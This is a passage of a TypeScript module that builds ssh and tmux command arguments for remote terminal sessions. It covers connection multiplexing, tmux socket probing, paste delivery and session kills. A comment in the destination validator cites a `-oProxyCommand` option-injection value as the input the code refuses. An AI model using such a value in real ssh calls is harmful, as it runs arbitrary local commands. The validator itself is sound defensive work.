// Pure ssh/tmux argv + remote-command builders for SSH projects. No electron/node-pty imports
// — unit-testable in isolation. The electron/spawn wiring lives in ssh-project.ts + pty-manager.
import os from 'os'
import path from 'path'
import { createHash } from 'crypto'
import {
  posixQuote,
  quoteRemotePath,
  remoteTmuxCommand,
  remoteTmuxPathPrologue,
  type SshConnection
} from '../../shared/ssh'
import {
  TMUX_SOCKET,
  assertPasteTarget,
  assertPasteBuffer,
  exactPaneTarget,
  pasteBufferName,
  type PasteDelivery
} from '../tmux-naming'
import { sanitizePasteText } from '../paste-injection'
import { typedInputScript } from '../typed-input'
import { canControlCanvas } from '../../shared/agents/config'
import { COMBINED_PANE_MARKER, PS_FOREGROUND_FLAGS, REMOTE_PANE_OWNER_FMT } from '../agents/pane-owner'
import { VISIBLE_CAPTURE_FORMAT, capturePaneTarget } from '../capture-route'
import type { KillAnswer } from '../pending-remote-kills'
// Dependency-free (no node-pty): safe to import from these pure builders.

/**
 * The tmux socket an SSH project's sessions live on, ON THE HOST — and it is the SAME socket a
 * nodeterm running on that host uses (`TMUX_SOCKET`), deliberately.
 *
 * Both sides read the same `.nodeterm/project.json` and name every session `nt-<nodeId>`, so the
 * socket was the only thing keeping them apart: with a socket of its own (`nodeterm-rmt`, until
 * 2026-11) a canvas opened locally on the server and the same folder opened over SSH from a laptop
 * were two tmux servers holding same-named sessions that never saw each other, and every switch of
 * machines cold-restored into a fresh shell (field report; the mobile half was issue #1319). The
 * original "never collide with the user's own tmux" rationale is satisfied by `node-terminal`
 * already — the user's own tmux is on `default`.
 *
 * Kept as its own export because the remote builders read as "the remote socket" and the two could
 * legitimately diverge again (a host-side setting, say); `unified-socket.test.ts` pins the equality.
 */
export const RMT_TMUX_SOCKET: string = TMUX_SOCKET

/**
 * The socket the SSH path used BEFORE the unification. Nothing is CREATED here any more, but a
 * session an older build left here is ADOPTED in place — re-attached, written to, captured and
 * killed on this socket — for as long as it lives (`sessionSocketProbe`, which is also where the
 * incident that forced this is written down). The first-merged unification did the opposite: it
 * cold-restored the node onto `TMUX_SOCKET` "exactly as after a host reboot" and left the original
 * running as an orphan. A reboot ends the old process; an upgrade does not, so that turned every
 * upgrade into a duplicated, half-resumed canvas. The sweeps (session memory, dev ports), the
 * reaper and the by-name kill still list this socket for what no node claims.
 */
export const LEGACY_RMT_TMUX_SOCKET = 'nodeterm-rmt'

/**
 * Every remote command that invokes `tmux` goes through this: the PATH-append prologue
 * (`remoteTmuxPathPrologue`, issue #449) plus the command. Without it a bare `tmux` dies with
 * `command not found` on any host whose ssh exec-channel PATH misses the install dir — most
 * visibly macOS with Homebrew's tmux in `/opt/homebrew/bin`. The prologue is one assignment, so
 * the command's own exit code (what `probeSaysAbsent` and every caller reads) is unchanged.
 * Exported for the pane-input builders (`pane-input.ts`), which build their remote commands beside
 * their local twins rather than here.
 */
export function tmuxCmd(body: string): string {
  return `${remoteTmuxPathPrologue()}${body}`
}

/** The shell variable `sessionSocketProbe` sets, as the word a builder splices after `tmux -L`. */
export const SESSION_SOCKET_REF = '"$_nts"'

/**
 * WHICH SOCKET HOLDS THIS SESSION, decided on the host, in the same shell line that then uses it.
 *
 * The unification (2026-11) moved every SSH spawn onto `RMT_TMUX_SOCKET` and, as first merged,
 * simply stopped looking at `LEGACY_RMT_TMUX_SOCKET`. A session living there was therefore
 * invisible on the first launch after the upgrade: `new-session -A` on the new socket found nothing
 * and CREATED a second `nt-<id>`, the node cold-restored, and the original — a live agent CLI with
 * its conversation — kept running detached beside it. Measured on the reporting host (2026-11-15):
 * 27 nodes respawned in one second, 13 of them into a bare `claude` with no `--resume`, while all
 * 27 originals (and 45 more) sat on the legacy socket holding RAM.
 *
 * tmux cannot move a session between servers, so the session is ADOPTED where it is: when the
 * unified socket does not hold the name and the legacy one does, every command about that session
 * targets the legacy socket. Nothing is ever CREATED there by choice — a name neither socket holds
 * resolves to the unified one — so the legacy server only drains as its sessions end.
 *
 * Stateless on purpose. The desktop could remember "this node is on the legacy socket", but most
 * commands here run for nodes it holds no live session for (after an app restart, for a backgrounded
 * project), and a remembered answer outlives the session it was about. Asking costs one host-local
 * `has-session` (two when the unified socket misses) inside an ssh exec we were making anyway.
 *
 * The unified socket WINS when both hold the name: that is what the first-merged build left behind
 * on every host it ran against, and the pane the user has been typing into since is the new one.
 *
 * `</dev/null` because several callers ride a payload on the ssh child's stdin (`load-buffer -`);
 * the probe must never be the one that reads it. The exact `=name` target is double-quoted — under
 * zsh a bare leading `=` is a command lookup — and the id is spliced only when it is the
 * `[A-Za-z0-9._-]` shape `sessionName()` produces; anything else gets the unified socket and no
 * probe, so a hostile id never reaches a shell line through here.
 */
export function sessionSocketProbe(sessionId: string): string {
  if (!/^[A-Za-z0-9._-]+$/.test(sessionId)) return `_nts=${RMT_TMUX_SOCKET}; `
  const t = `"=${sessionId}"`
  return (
    `_nts=${RMT_TMUX_SOCKET}; ` +
    `tmux -L ${RMT_TMUX_SOCKET} has-session -t ${t} </dev/null >/dev/null 2>&1 || ` +
    `{ tmux -L ${LEGACY_RMT_TMUX_SOCKET} has-session -t ${t} </dev/null >/dev/null 2>&1 && _nts=${LEGACY_RMT_TMUX_SOCKET}; }; `
  )
}

/** `tmuxCmd` for a command about ONE session: PATH prologue, the socket probe, then the body —
 *  which names the socket as `SESSION_SOCKET_REF`. The body stays last, so its exit code is the
 *  command's, exactly as with `tmuxCmd`. */
export function sessionTmuxCmd(sessionId: string, body: string): string {
  return tmuxCmd(`${sessionSocketProbe(sessionId)}${body}`)
}

/**
 * Per-project ControlMaster socket path. Deliberately SHORT and space-free. The macOS userData dir
 * (`~/Library/Application Support/<app>`) cannot host the socket: it both exceeds the unix-domain
 * socket `sun_path` limit (104 bytes — and ssh appends a ~17-char temp suffix while binding the
 * master, pushing a ~102-char path over) AND contains a space, which ssh's `-o ControlPath=` parser
 * rejects ("extra arguments at end of line"). Either makes the master silently fail to bind. So we
 * hash the project id to a fixed length under a short home dir (`~/.nodeterm/ssh-cm/`) — the master
 * socket then always binds, regardless of project id or platform userData location.
 */
export function controlPathFor(projectId: string): string {
  const id = createHash('sha256').update(projectId).digest('hex').slice(0, 16)
  return path.join(os.homedir(), '.nodeterm', 'ssh-cm', `${id}.sock`)
}

/**
 * One `user@host` destination argv element, refused when it could be anything else. A leading `-`
 * makes ssh parse the whole element as an OPTION (`-oProxyCommand=…@host` runs a local command), and
 * whitespace or a control character is never part of a real user or host name. Every argv this module
 * builds passes through here, so no caller — a hand-edited project file, a relay peer, a future
 * dialog — can turn an endpoint into ssh options.
 */
export function sshDestination(conn: Pick<SshConnection, 'user' | 'host'>): string {
  for (const [field, v] of [['user', conn.user], ['host', conn.host]] as const) {
    // eslint-disable-next-line no-control-regex
    if (typeof v !== 'string' || (field === 'host' && v === '') || v.startsWith('-') || /[\s\u0000-\u001f\u007f]/.test(v)) {
      throw new Error(`refusing ssh ${field} ${JSON.stringify(String(v)).slice(0, 80)}: not a valid ${field}`)
    }
  }
  return `${conn.user}@${conn.host}`
}

function target(conn: SshConnection): string {
  return sshDestination(conn)
}

function portArgs(conn: SshConnection): string[] {
  return ['-p', String(conn.port ?? 22)]
}

/**
 * `IdentitiesOnly=yes` + `-i` when the connection names a key, nothing otherwise. The pairing
 * exists because of `AddKeysToAgent` (masterArgs): an agent accumulates keys, and without
 * IdentitiesOnly ssh offers EVERY agent key before the configured one. Each rejected offer spends
 * one of the server's `MaxAuthTries` (default 6), so a well-stocked agent ended the connection
 * with "Too many authentication failures" before the configured key was ever offered (measured
 * against a real sshd: 8 junk agent keys plus `-i` = disconnected; the same with IdentitiesOnly
 * connects). IdentitiesOnly does NOT bypass the agent for the named key: ssh still has the agent
 * sign it, so the no-reprompt behavior survives (measured: askpass removed entirely, agent
 * holding the key, zero prompts). With NO configured key this must stay empty, because
 * IdentitiesOnly would then disable agent keys outright and break the very reconnect path
 * AddKeysToAgent provides.
 */
function identityArgs(conn: SshConnection): string[] {
  return conn.identityFile ? ['-o', 'IdentitiesOnly=yes', '-i', conn.identityFile] : []
}

/**
 * Honor a config-level `IdentityAgent SSH_AUTH_SOCK` (issue #427). When the `ssh -G` probe
 * (agent-probe.ts) determined that this host's effective config routes it at the ENVIRONMENT's
 * agent, pin the user's ambient login-agent socket on the command line: a command-line `-o` is
 * first-obtained, so it beats both the config line (which would re-read our overridden env and
 * land back on the app-private agent) and the env override itself. Empty for every connection the
 * probe did not mark — byte-identical legacy argv.
 */
function agentArgs(conn: SshConnection): string[] {
  return conn.identityAgentSock ? ['-o', `IdentityAgent=${conn.identityAgentSock}`] : []
}

/** Args for the backgrounded multiplexing master (the one auth happens here). */
export function masterArgs(conn: SshConnection, controlPath: string): string[] {
  const args = [
    '-M',
    '-N',
    '-o',
    'ControlMaster=auto',
    '-o',
    `ControlPath=${controlPath}`,
    '-o',
    'ControlPersist=300',
    '-o',
    'BatchMode=no',
    // Unknown host → record it and connect, instead of aborting. The master is backgrounded
    // (`-M -N`, no tty), so the default `StrictHostKeyChecking=ask` can never get its yes/no
    // answered and the whole connection fails — the "server not in known_hosts" error users hit.
    // `accept-new` auto-accepts a FIRST-SEEN host key (writing it to known_hosts) but STILL
    // refuses a host whose recorded key later CHANGED, so MITM protection on known hosts stays.
    '-o',
    'StrictHostKeyChecking=accept-new',
    // Keepalives on the ONE connection every terminal multiplexes over: keep NAT/firewall
    // entries warm, and detect a dead link in ~60s (15s × 4) instead of hanging half-dead
    // after sleep/wake or a network change. The client then exits 255 and the renderer's
    // SshReconnector takes over.
    '-o',
    'ServerAliveInterval=15',
    '-o',
    'ServerAliveCountMax=4',
    // Bound the TCP-connect phase. connect() waits on the master PROCESS for keyed connections
    // (a passphrase prompt can take minutes), so a black-holed TCP connect must fail through ssh
    // itself rather than ride that long window for the kernel's ~75s of SYN retries. Auth,
    // including the passphrase prompt, is not covered by ConnectTimeout, so no slow human is
    // ever cut off by this.
    '-o',
    'ConnectTimeout=15',
    // The master has no tty, so it can never complete password or keyboard-interactive auth: the
    // best it can do is submit an EMPTY credential, which OpenSSH does silently, once per allowed
    // prompt. Every connect against a password-auth host therefore produced several FAILED logins,
    // and because the app retries on its own timers (reconnector backoff, 45s watchdog, resume,
    // tab switches) a single evening was enough to trip the host's own fail2ban and lock the user
    // out with "Connection closed by <host>". Refusing both methods up front means the master
    // fails honestly on publickey alone and never spends a login attempt it cannot win.
    //
    // Do NOT express this as `NumberOfPasswordPrompts=0`: that counter also bounds the KEY
    // PASSPHRASE retry loop in OpenSSH's load_identity_file, so zero means an encrypted key is
    // tried once with an empty passphrase and then abandoned WITHOUT ever invoking SSH_ASKPASS.
    // It silently disables passphrase prompting altogether, which an end-to-end test against a
    // real sshd caught and no unit test could.
    '-o',
    'PasswordAuthentication=no',
    '-o',
    'KbdInteractiveAuthentication=no',
    // Load a successfully unlocked key into the agent named by SSH_AUTH_SOCK. An AGENT, not this
    // app, is the passphrase cache: the next master (reconnect, watchdog respawn) authenticates
    // through it and never re-prompts (measured against a real sshd: second connect, fresh master,
    // zero askpass invocations, even with SSH_ASKPASS removed), and the decrypted key sits in a
    // purpose-built process instead of a plaintext string in Electron main memory — which is why
    // the old in-app passphrase cache was deleted in its favor.
    //
    // WHICH agent is the app's choice, and it is not the user's: main points SSH_AUTH_SOCK at an
    // app-private agent it spawns and kills (src/main/remote-ssh/ssh-agent.ts), so the unlock is
    // scoped to one app run instead of living in the login agent until logout. Read that file
    // before assuming a key unlocked here survives a quit.
    //
    // Harmless when no agent is reachable at all: ssh skips the add silently (measured: not one
    // stderr line, so nothing for lastSshErrorLine to mistake for a failure cause) and simply
    // prompts again next time.
    //
    // OMITTED for a pinned-agent connection (agentArgs): there the designated agent is the user's
    // LOGIN agent, and forcing AddKeysToAgent=yes would load an askpass-unlocked key into it until
    // logout — the exact leak the app-private agent exists to close. The user's own ~/.ssh/config
    // decides for that host instead (and their key is normally already in that agent, which is why
    // they wrote `IdentityAgent SSH_AUTH_SOCK` in the first place).
    ...(conn.identityAgentSock ? [] : ['-o', 'AddKeysToAgent=yes']),
    ...agentArgs(conn),
    ...portArgs(conn),
    ...identityArgs(conn)
  ]
  args.push(target(conn))
  return args
}

/**
 * Args for a child ssh that reuses the master socket; `remote` is an optional remote command.
 *
 * `ControlMaster=auto`, NOT `no` — this is the self-heal half of the churn fix. With a live
 * master both behave identically (the child muxes over the socket, no new TCP/auth). But when
 * the master is gone and its socket file is absent, `no` made every child SILENTLY fall back to
 * a fresh direct connection — one full TCP+auth+close per poll (~2-3/s while the app is open;
 * a field report counted ~72k root logins in 24h on one host), invisible because everything
 * kept working. With `auto` + `ControlPersist`, the FIRST such child rebuilds a persistent
 * background master and every later child muxes over it. A leftover DEAD socket file still
 * blocks `auto` from binding (ssh refuses: "ControlSocket … already exists, disabling
 * multiplexing" → direct fallback), which is what the manager's watchdog exists for
 * (`ssh-project.ts` — periodic `-O check`, unlink stale socket, respawn master).
 */
export function childArgs(conn: SshConnection, controlPath: string, remote?: string): string[] {
  const args = [
    '-o',
    'ControlMaster=auto',
    '-o',
    `ControlPath=${controlPath}`,
    '-o',
    'ControlPersist=300',
    // Matters when this child is the one that actually touches the host (it became the master, or
    // fell back to a direct connection because the master was gone): a first-seen host key must be
    // recorded and accepted rather than abort a backgrounded, tty-less exec. See masterArgs.
    '-o',
    'StrictHostKeyChecking=accept-new',
    // Meaningful only when this child ends up owning the transport (became the master, or fell
    // back to a direct connection) — a mux client rides the master's keepalives. Same values as
    // masterArgs, for the same reason: detect a dead link in ~60s instead of hanging half-dead.
    '-o',
    'ServerAliveInterval=15',
    '-o',
    'ServerAliveCountMax=4',
    ...portArgs(conn)
  ]
  // The key matters exactly when mux is NOT available (fallback / becoming master) — the case
  // the old childArgs ignored: with a non-default identityFile every fallback exec failed auth.
  // identityArgs also pins the offer (IdentitiesOnly) so that same fallback cannot burn the
  // server's MaxAuthTries on unrelated agent keys; the agent still signs the pinned key, which
  // is the only way a tty-less child can use an ENCRYPTED key at all (it has no askpass wiring).
  // agentArgs matters in the same fallback case, for the same reason as masterArgs: the child's
  // env points at the app-private agent, and only the pin routes it back at the login agent the
  // user's config asked for.
  args.push(...agentArgs(conn))
  args.push(...identityArgs(conn))
  args.push(target(conn))
  if (remote !== undefined) args.push(remote)
  return args
}

export function checkMasterArgs(conn: SshConnection, controlPath: string): string[] {
  return ['-O', 'check', '-o', `ControlPath=${controlPath}`, ...portArgs(conn), target(conn)]
}
/**
 * A real round trip over the master: open one session channel and run `true`. This is the
 * liveness question `-O check` cannot answer. `-O check` is served by the master PROCESS over the
 * local control socket, so it says "Master running" for a master whose TCP died under a sleep:
 * measured against a black-holed connection, `-O check` exited 0 while a mux'd command hung until
 * ServerAlive gave up ~74 s later. A channel open has to reach sshd and come back, so a
 * half-dead master cannot answer it. The caller bounds it with a timeout; a TIMEOUT is the only
 * verdict that means dead (see `SshProjectManager.revalidateAll`).
 *
 * `ControlMaster=no`: if the socket is gone this must not become a fresh master (which would
 * answer on the new connection and say nothing about the old one). `BatchMode=yes`: if ssh falls
 * back to a direct connection it must never park on a prompt with no one to answer it.
 */
export function masterRoundTripArgs(conn: SshConnection, controlPath: string): string[] {
  return [
    '-o',
    'ControlMaster=no',
    '-o',
    `ControlPath=${controlPath}`,
    '-o',
    'BatchMode=yes',
    ...portArgs(conn),
    target(conn),
    'true'
  ]
}
export function exitMasterArgs(conn: SshConnection, controlPath: string): string[] {
  return ['-O', 'exit', '-o', `ControlPath=${controlPath}`, ...portArgs(conn), target(conn)]
}
/**
 * Every nodeterm tmux session on the host, by name.
 *
 * The host's own session list is the DURABLE record of which nodes run there. Our live pty map is
 * not: `PtyManager.kill()` forgets a session on detach, so a backgrounded project's nodes vanish
 * from it entirely — which is exactly the state the reconnect resync runs in. `list-sessions`
 * exits non-zero when no server is running; the caller reads that as "no sessions", not an error.
 * The format is single-quoted so `#{…}` reaches the remote tmux verbatim rather than being eaten
 * by the remote shell (same idiom as `remotePaneCommandArgs`).
 */
export function remoteListSessionsArgs(conn: SshConnection, controlPath: string): string[] {
  return childArgs(
    conn,
    controlPath,
    tmuxCmd(
      // Both sockets, one exec: a session still on the legacy socket is ADOPTED
      // (`sessionSocketProbe`), so it must also read as PRESENT here — this list is what decides
      // warm vs cold, and "cold" types `claude --resume` into the pane. The exit code stays the
      // unified socket's own (1 = no server = evidence of absence), except that a legacy server
      // that listed something turns that 1 into 0: the host does hold sessions.
      `a=$(tmux -L ${RMT_TMUX_SOCKET} list-sessions -F '#{session_name}'); r=$?; ` +
        `b=$(tmux -L ${LEGACY_RMT_TMUX_SOCKET} list-sessions -F '#{session_name}' 2>/dev/null); ` +
        `[ -n "$b" ] && [ "$r" = 1 ] && r=0; ` +
        `printf '%s\\n%s\\n' "$a" "$b"; exit $r`
    )
  )
}

/** One session name per non-empty line. */
export function parseRemoteSessionNames(stdout: string): string[] {
  return stdout
    .split('\n')
    .map((line) => line.trim())
    .filter((line) => line.length > 0)
}

/**
 * Deliver text (and optionally Enter) into a node's REMOTE tmux session — the remote counterpart
 * of `PtyManager.sendText`'s local path (dictation insert, /rename, /branch, note pushes). ONE
 * remote command, so everything runs strictly in order on the remote host with no second network
 * round trip.
 *
 * THE TEXT IS NOT IN THIS ARGV. It rides the ssh child's STDIN into `tmux load-buffer -b … -`.
 * Two reasons, and both of them bit the previous version:
 *
 *  - ARG_MAX. `set-buffer -- "$text"` / `send-keys -l -- '<text>'` puts the whole payload in one
 *    argument, and a single argument is capped at MAX_ARG_STRLEN (128 KB). Measured locally: a
 *    300 KB payload dies with "Argument list too long"; the same payload through `load-buffer -`
 *    lands intact. A scrollback paste or a long note push is not a hypothetical size.
 *  - This repo's standing rule: no payload on a command line. It also retires the `posixQuote`
 *    of an attacker-influenced body into a remote shell line entirely — there is nothing left to
 *    quote.
 *
 * FRAMING is tmux's job now, not ours. See `localTmuxPasteArgs` for the whole measurement: the
 * old `#{bracket_paste_flag}` conditional needed tmux 3.7 on the REMOTE host and silently
 * degraded to a raw-newline mangle on every older one, while `paste-buffer -p` has consulted the
 * pane's real bracketed-paste state since tmux 1.7 (2012). The remote host's tmux version stops
 * being something this feature depends on.
 *
 * `sanitizePasteText` still runs — at the CALLER (`PtyManager.sendText`), once, for both paths,
 * on the bytes that go down stdin. tmux inserting the frame does not make a payload-supplied
 * `ESC[201~` harmless: it would still close the frame early and turn the rest into key input.
 *
 * The `#{pane_in_mode}` format and the inner `send-keys` command string are single-quoted so the
 * remote SHELL passes them through verbatim — `#…` at the start of a word is a comment to sh, and
 * the inner command is one tmux argument. `sessionId` is spliced unquoted, exactly as every
 * sibling builder here does, and that is safe only because `sessionName()` sanitises to
 * `[A-Za-z0-9_-]`; `localTmuxPasteArgs` asserts it for both paths (`assertPasteTarget`).
 */
export function remoteTmuxPasteArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string,
  buffer: string,
  enter: boolean
): string[] {
  assertPasteTarget(sessionId, buffer)
  const tmux = `tmux -L ${SESSION_SOCKET_REF}`
  // EXACT target (`exactPaneTarget`): a bare name prefix-matches a longer session on a miss.
  // Quoted for the remote shell where it is a word of its own (zsh expands a leading `=`); inside
  // the single-quoted `if-shell` body tmux's own lexer reads it.
  const pane = exactPaneTarget(sessionId)
  const t = posixQuote(pane)
  let cmd =
    `${tmux} load-buffer -b ${buffer} - ';' ` +
    `if-shell -F -t ${t} '#{pane_in_mode}' 'send-keys -t ${pane} -X cancel' ';' ` +
    `paste-buffer -d -p -r -b ${buffer} -t ${t}`
  if (enter) cmd += ` ';' send-keys -t ${t} Enter`
  return childArgs(conn, controlPath, sessionTmuxCmd(sessionId, cmd))
}

/**
 * ── DELETED: `remoteTmuxFramedPasteArgs` / `remoteFramedDelivery` ───────────────────────────────
 *
 * The remote mirror of the framed-plan trio deleted in tmux-naming.ts — see the tombstone there
 * for the whole measurement (issue #453: tmux ≥ 3.7 passes paste-buffer content through vis(3),
 * so a payload-carried `ESC[200~` arrives as the literal text `^[[200~`). The SSH leg was the
 * WORSE case: the remote host's tmux is whatever the server runs, so the mangle appeared and
 * disappeared per host. The envelope now rides `remotePasteDelivery` above (`-p` + a separate
 * Enter, `PtyManager.sendEnvelope`), exactly like every other remote write.
 */

/**
 * The TYPED delivery on the REMOTE server (see core/typed-input.ts): the same fixed script, run
 * under `sh -c` so it does not depend on the user's login shell, with the text on stdin — never on
 * the remote command line, where it would sit in the host's process list.
 */
export function remoteTypedArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string,
  buffer: string
): string[] {
  return childArgs(
    conn,
    controlPath,
    // The script runs under its own `sh`, which does not see this line's variables: hand the probed
    // socket over as that process's environment.
    sessionTmuxCmd(
      sessionId,
      `_nts="$_nts" sh -c ${posixQuote(typedInputScript('tmux', SESSION_SOCKET_REF, sessionId, buffer))}`
    )
  )
}

/**
 * A bare Enter into the remote pane — the remote half of `sendText`'s empty-payload case.
 *
 * It is not a special case invented here: `sendText('', { enter: true })` means "submit whatever
 * is composed", and the legacy two-step did exactly this (an empty literal send is a no-op, then
 * the Enter). It has to bypass `remoteTmuxPasteArgs` because `load-buffer -` given zero bytes
 * creates NO buffer, so the `paste-buffer` after it fails and tmux abandons the rest of the
 * command list — including the Enter. Measured.
 *
 * `sessionId` is spliced unquoted like every sibling, and — as of review — asserted like every
 * sibling. It was the one new builder in this change that opted out. Unreachable today, because
 * `sessionName()` sanitises to `[A-Za-z0-9_-]` before anything gets here, but a splice that is
 * safe only because some caller upstream happens to be strict is one refactor from an injection,
 * and this PR's own rule is that the guarantee lives at the splice.
 */
export function remoteTmuxEnterArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string,
  opts?: { cursorLeftFirst?: boolean }
): string[] {
  assertPasteTarget(sessionId)
  // `cursorLeftFirst`: a typed message ending in `\` (core/typed-input.ts `endsWithBackslash`).
  const keys = opts?.cursorLeftFirst === true ? 'Left Enter' : 'Enter'
  return childArgs(
    conn,
    controlPath,
    sessionTmuxCmd(sessionId, `tmux -L ${SESSION_SOCKET_REF} send-keys -t ${posixQuote(exactPaneTarget(sessionId))} ${keys}`)
  )
}

/** `delete-buffer` on the REMOTE server — the sweep for a remote paste that never ran. */
export function remoteDeleteBufferArgs(
  conn: SshConnection,
  controlPath: string,
  buffer: string,
  /** The session the paste was for — the buffer lives on THAT session's server
   *  (`sessionSocketProbe`). Omitted = the unified socket. */
  sessionId?: string
): string[] {
  assertPasteBuffer(buffer)
  return childArgs(
    conn,
    controlPath,
    sessionId === undefined
      ? tmuxCmd(`tmux -L ${RMT_TMUX_SOCKET} delete-buffer -b ${buffer}`)
      : sessionTmuxCmd(sessionId, `tmux -L ${SESSION_SOCKET_REF} delete-buffer -b ${buffer}`)
  )
}

/**
 * The plan for a REMOTE delivery — the exact mirror of `localPasteDelivery`, and deliberately the
 * same three decisions (sanitize, empty body, per-call buffer) taken by calling the SAME code
 * rather than by writing them out again here. Drift between the two legs is how the ESC rule
 * survived being missing on one of them once already.
 */
export function remotePasteDelivery(
  conn: SshConnection,
  controlPath: string,
  sessionId: string,
  text: string,
  enter: boolean
): PasteDelivery | null {
  const body = sanitizePasteText(text)
  if (body.length === 0) {
    if (!enter) return null
    return { args: remoteTmuxEnterArgs(conn, controlPath, sessionId), body: '', cleanup: null }
  }
  const buffer = pasteBufferName()
  return {
    args: remoteTmuxPasteArgs(conn, controlPath, sessionId, buffer, enter),
    body,
    cleanup: remoteDeleteBufferArgs(conn, controlPath, buffer, sessionId)
  }
}
/**
 * Did a FAILED `tmux has-session` probe actually say the session is absent? Only tmux's own
 * exit 1 ("can't find session" / "no server running") does. Anything else — ssh's 255 (a dead
 * or mid-reconnect ControlMaster), 127 (tmux off the remote PATH), a spawn error with no
 * numeric code — is a failed READ, and a failed read is never evidence of absence. Reading a
 * transport failure as "cold" made the desktop replay scrollback and type `claude --resume …`
 * into a LIVE fullscreen Claude session; the mangled line then landed in the agent's
 * conversation as a user prompt (field report). Unknown ⇒ warm attach, which types nothing.
 */
export function probeSaysAbsent(err: unknown): boolean {
  return (err as { code?: unknown } | null)?.code === 1
}
/**
 * Did the HOST turn this ssh child away because its connection already carries all the sessions it
 * allows (`MaxSessions`), and the child's own fallback login did not get through either?
 *
 * Different from no answer, and safer: the command never reached a shell and never will, while one
 * that timed out may still land when the link thaws. Matched on the two sentences the transports
 * write (OpenSSH's mux client; `native-mux.ts` on Windows) AND ssh's own 255: a refused child whose
 * fallback login worked prints the same line and then exits with the remote command's status.
 */
export function sshSessionRefused(code: unknown, stderr: unknown): boolean {
  return (
    code === 255 &&
    /Session open refused by peer|the server refused more sessions/.test(String(stderr ?? ''))
  )
}
/**
 * Every tmux socket a nodeterm session can be living on, on ONE machine — used when we are asked to
 * end a session by NAME and do not know which socket holds it.
 *
 * Both can exist on the same host: `node-terminal` is what every nodeterm uses now (running ON the
 * machine or SSH-ing INTO it), `nodeterm-rmt` is where a pre-unification build put an SSH project's
 * sessions (`LEGACY_RMT_TMUX_SOCKET`). The session-memory sweep lists both (`session-memory.ts`,
 * `session-memory-remote.ts`) — so a kill that only ever targeted one of them promised something it
 * could not do for every row that came off the other.
 *
 * Deliberately NOT the same constant the sweep and the reaper use, even though it holds the same two
 * names: for THEM the order is load-bearing (the sweep's `bySession` is first-wins, so the order
 * decides which socket a duplicate name is attributed to), and for a kill it means nothing. Sharing
 * one array would silently couple a de-duplication preference to a kill list.
 */
export const KILL_TMUX_SOCKETS: readonly string[] = [TMUX_SOCKET, LEGACY_RMT_TMUX_SOCKET]

/**
 * Which local sockets a destroy must attempt.
 *
 * `liveSocket` is the socket of the session we actually HOLD, which we know is the right one: one
 * kill, and the fan-out below can never reach the ordinary path.
 *
 * With no live session the name is all we have, and then it depends on who is asking:
 *  - `everySocket: false` (the default, and every ordinary caller) → the local socket only. An
 *    ordinary node-× on a node that was never mounted in THIS process — the common case after an
 *    app restart — has no business speculating at the legacy `nodeterm-rmt`, which carries the
 *    sessions a pre-unification build on ANOTHER machine SSHed in to spawn here.
 *  - `everySocket: true` → every socket the name could be on. Only the session-memory panel's
 *    speculative kill asks for this, and it is the one caller that has earned it: the panel sweeps
 *    BOTH sockets, so an orphan row genuinely can be on either, and a kill aimed at one of them
 *    showed a confirm reading "this stops its tmux session" and then killed nothing at all.
 */
export function localKillSockets(
  liveSocket: string | null,
  everySocket = false
): readonly string[] {
  if (liveSocket) return [liveSocket]
  return everySocket ? KILL_TMUX_SOCKETS : [TMUX_SOCKET]
}

/**
 * `=` forces tmux to match the target EXACTLY. Without it tmux falls back to fnmatch and then to
 * PREFIX matching when the name is not found — and "not found" is the normal case for every kill we
 * fire speculatively at a socket. Node ids end in a counter (`term-<base36 ms>-1`), so `nt-…-1` is a
 * prefix of `nt-…-12`: a miss could kill a DIFFERENT session. The reaper already kills this way
 * (`session-budget.ts`) for the same reason.
 */
function exactTarget(sessionId: string): string {
  return `=${sessionId}`
}

/** Local `tmux kill-session` argv (the binary is resolved by the caller). */
export function localTmuxKillArgs(socket: string, sessionId: string): string[] {
  return ['-L', socket, 'kill-session', '-t', exactTarget(sessionId)]
}

export function remoteTmuxKillArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string,
  socket?: string
): string[] {
  // Quoted: on a zsh login shell an unquoted word starting with `=` is a command-path lookup.
  const kill = (word: string): string => `tmux -L ${word} kill-session -t ${posixQuote(exactTarget(sessionId))}`
  // No socket named = "this node's session, wherever it lives": the one the probe resolves, so an
  // ADOPTED legacy session ends with its node instead of leaking as an orphan.
  return childArgs(
    conn,
    controlPath,
    socket === undefined ? sessionTmuxCmd(sessionId, kill(SESSION_SOCKET_REF)) : tmuxCmd(kill(socket))
  )
}

/**
 * One kill per socket, for a caller that knows only the session NAME and does not know which socket
 * carries it — i.e. `SshProjectManager.killSessions({ everySocket: true })`, which is the
 * session-memory panel's route. Project deletion does NOT use this: it knows its own nodes, they
 * are all on the SSH project's own socket, and speculating at the host's `node-terminal` would aim
 * at sessions a nodeterm running ON that host owns.
 *
 * Best-effort by contract: tmux exits non-zero with "can't find session" on every socket that does
 * not hold it, and that is an expected, ignored outcome rather than a failure.
 */
export function remoteTmuxKillEverySocketArgs(
  conn: SshConnection,
  controlPath: string,
  sessionId: string
): string[][] {
  return KILL_TMUX_SOCKETS.map((socket) => remoteTmuxKillArgs(conn, controlPath, sessionId, socket))
}

/**
 * Exit statuses of the OWED kill line (`remoteTmuxKillOwedArgs`) that are not tmux's own 0 and 1.
 * Chosen clear of everything else a kill child can end with: the shell's 2/126/127, the runner's
 * 124 for "no exit status", 128+n for a signal and ssh's 255.
 *
 * - `SPARED`: the host looked and left the session running, because it was started, or somebody
 *   attached to it, after the request was made. An ANSWER: the request is void.
 * - `UNREAD`: the host could not say when the session was started or last attached to (tmux
 *   printed nothing, or something that is not a time). Not an answer: nothing was ended and the
 *   request stands.
 */
export const REMOTE_KILL_SPARED_EXIT = 96
export const REMOTE_KILL_UNREAD_EXIT = 97

/**
 * How much older than the request a session must be before an owed kill ends it, in seconds.
 *
 * tmux stamps a session in whole seconds and `date +%s` answers in whole seconds, so two readings
 * one second apart can be 0.1 s or 1.9 s apart; and the age below is taken before the line travels,
 * so it is short by the time the line spent on the way. Both errors point the same, wrong, way: a
 * session started (or attached to) just AFTER the request reads as older than it. The margin
 * absorbs them. Its price is the opposite case: a session started or attached to in the last few
 * seconds before a request that could not be delivered is left running. That one is visible in the
 * session-memory panel; live work ended under somebody is not recoverable.
 */
export const REMOTE_KILL_AGE_MARGIN_S = 5

/**
 * `kill-session` for a kill that is OWED (core/pending-remote-kills.ts): it ends the session only
 * when the session is older than the request, judged on the HOST (issue #1420).
 *
 * WHY. A request that could not be delivered is paid at some later connect, and an SSH project's
